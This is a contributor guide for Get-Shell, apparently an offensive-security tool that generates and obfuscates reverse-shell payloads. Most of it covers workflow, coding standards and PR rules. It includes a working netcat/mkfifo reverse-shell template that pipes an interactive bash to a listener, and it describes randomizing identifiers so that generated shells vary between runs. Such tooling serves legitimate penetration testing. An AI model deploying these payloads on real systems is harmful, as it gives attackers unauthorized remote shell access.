# Contributing to Get-Shell

Thank you for wanting to improve Get-Shell. This document is the **developer's bible** — read it before opening a PR to avoid back-and-forth in review.

---

## Table of Contents

1. [Workflow](#1-workflow)
2. [The Payload Contract](#2-the-payload-contract)
3. [Template Placeholder Reference](#3-template-placeholder-reference)
4. [Coding Standards](#4-coding-standards)
5. [Testing Your Payload](#5-testing-your-payload)
6. [Submitting a PR](#6-submitting-a-pr)
7. [What We Will NOT Merge](#7-what-we-will-not-merge)

---

## 1. Workflow

```
Fork → Clone → Branch → Develop → Test → PR
```

```bash
# Fork on GitHub, then:
git clone https://github.com/YOUR_USERNAME/Get-Shell.git
cd Get-Shell

# Create a feature branch — never commit directly to main
git checkout -b payload/nc-mkfifo          # new payload
git checkout -b fix/listener-windows-hang  # bug fix
git checkout -b docs/add-php-examples      # documentation
```

Branch naming convention:

| Type | Prefix | Example |
|---|---|---|
| New payload | `payload/` | `payload/socat-pty` |
| Bug fix | `fix/` | `fix/clipboard-crash` |
| Documentation | `docs/` | `docs/update-readme` |
| Refactor | `refactor/` | `refactor/loader-errors` |

---

## 2. The Payload Contract

Every payload is a Python class that **must** inherit from `payloads.base.Payload` and set the following attributes.

### Required Attributes

| Attribute | Type | Description |
|---|---|---|
| `name` | `str` | Unique identifier used on the CLI. Lowercase, underscores. |
| `os` | `str` | `"linux"`, `"windows"`, or `"any"` |
| `category` | `str` | `"terminal"`, `"web"`, `"staged"`, or a new category you define |
| `description` | `str` | One sentence shown in `list` output. |
| `template` | `str` | The shell payload string with placeholders (see §3). |
| `language` | `str` | `"bash"`, `"powershell"`, `"python"`, `"cmd"` — used by the obfuscator. |

### Optional Attributes

| Attribute | Type | Default | Description |
|---|---|---|---|
| `vars` | `list[str]` | `[]` | Placeholder names to fill with random identifiers. |

### Minimal Example

```python
# payloads/linux/nc_mkfifo.py
"""Netcat + mkfifo reverse shell for systems where nc -e is disabled."""

from payloads.base import Payload


class NcMkfifo(Payload):
    name        = "nc_mkfifo"
    os          = "linux"
    category    = "terminal"
    description = "mkfifo + nc pipe shell. Works when nc was compiled without -e."
    language    = "bash"

    vars = ["VAR_F"]          # {{VAR_F}} → random identifier per run

    template = (
        "rm /tmp/{{VAR_F}};mkfifo /tmp/{{VAR_F}};"
        "cat /tmp/{{VAR_F}}|/bin/bash -i 2>&1|"
        "nc {{LIP}} {{LPORT}} >/tmp/{{VAR_F}}"
    )
```

### Custom `render()` (Advanced)

Override `render()` only if the base substitution logic is insufficient. The signature is:

```python
def render(self, lip: str, lport: int, obfuscate: bool = False) -> str:
    ...
```

Call `super().render(lip, lport, obfuscate)` if you still want base substitution to run first.

---

## 3. Template Placeholder Reference

| Placeholder | Replaced with | Notes |
|---|---|---|
| `{{LIP}}` | Listener IP address | Resolved from `--lip` / `-i` / auto-detect |
| `{{LPORT}}` | Listener port (string) | From `--lport` |
| `{{VAR_X}}` | Random alphanumeric identifier | Declare in `vars = ["VAR_X"]`. All occurrences of the same `{{VAR_X}}` share one value per render call. |

**Placeholder rules:**
- `{{VAR_*}}` are replaced **before** `{{LIP}}` / `{{LPORT}}`.
- All random vars in one `render()` call are guaranteed unique.
- Use descriptive placeholder names — `VAR_SOCK` over `VAR_1`.

### Example trace

```python
vars = ["VAR_SOCK", "VAR_CMD"]
template = "${{VAR_SOCK}}=new...; ${{VAR_CMD}}=...; ${{VAR_SOCK}}.Connect(...)"

# render(lip="10.0.0.1", lport=4444)
# → VAR_SOCK = "aB3kQ7"
# → VAR_CMD  = "zR9mT2"
# → "$aB3kQ7=new...; $zR9mT2=...; $aB3kQ7.Connect(10.0.0.1, 4444)"
```

---

## 4. Coding Standards

- **PEP 8** compliance is enforced by CI (`flake8`, max line length 120).
- **Comments**: Write comments for *why*, not *what*. Skip them when the code is self-explanatory.
- **No global state**: Payload classes must be stateless — `render()` is called multiple times.
- **No hard-coded variable names**: Always use `{{VAR_*}}` for identifiers that appear in the generated shell code. Static names break the obfuscation value proposition.
- **One class per file**: Each `.py` file under `payloads/` should define exactly one `Payload` subclass.
- **Docstring at top of file**: One paragraph explaining what the shell does and any requirements (e.g., *"requires python3 on victim"*).

---

## 5. Testing Your Payload

```bash
# 1. Check it loads
python getshell.py list | grep <your_name>

# 2. Generate and inspect output manually
python getshell.py gen <your_name> --lport 4444

# 3. Generate with obfuscation — must not corrupt syntax
python getshell.py gen <your_name> --lport 4444 --obfuscate

# 4. Run at least twice — random vars must differ between runs
python getshell.py gen <your_name> --lport 4444
python getshell.py gen <your_name> --lport 4444

# 5. Lint
flake8 payloads/<os>/<your_file>.py --max-line-length=120

# 6. Live test (lab / VM only — never against targets you don't own)
python getshell.py gen <your_name> -i <iface> --lport 4444 --listen
# → run payload on a Linux VM and confirm shell drops
```

---

## 6. Submitting a PR

1. **Open an issue first** for anything non-trivial. Discuss before you code.
2. Make sure all 6 test steps above pass.
3. Keep PRs focused — one payload or one fix per PR.
4. Fill out the PR template completely. Incomplete PRs are closed.
5. PRs are merged after one maintainer approval + CI green.

**PR title format:**

```
payload: add nc_mkfifo linux terminal shell
fix: prevent clipboard crash when xclip missing
docs: add socat usage example to README
refactor: simplify loader error handling
```

---

## 7. What We Will NOT Merge

| ❌ | Reason |
|---|---|
| Payloads targeting specific CVEs or named products | Scope creep — this is a generic shell framework |
| AV-evasion / sandbox-detection logic | Out of scope and ethically grey |
| Payloads that require non-standard victim tooling without documenting it | Undocumented dependencies confuse users |
| PRs with no live test evidence | We can't verify it works |
| Hard-coded variable names in the shell code | Defeats randomization |
| Line length > 120 chars | flake8 CI will block it anyway |

---

<div align="center">
<sub>Questions? Open a <a href="../../issues">GitHub Issue</a> with the <code>question</code> label.</sub>
</div>
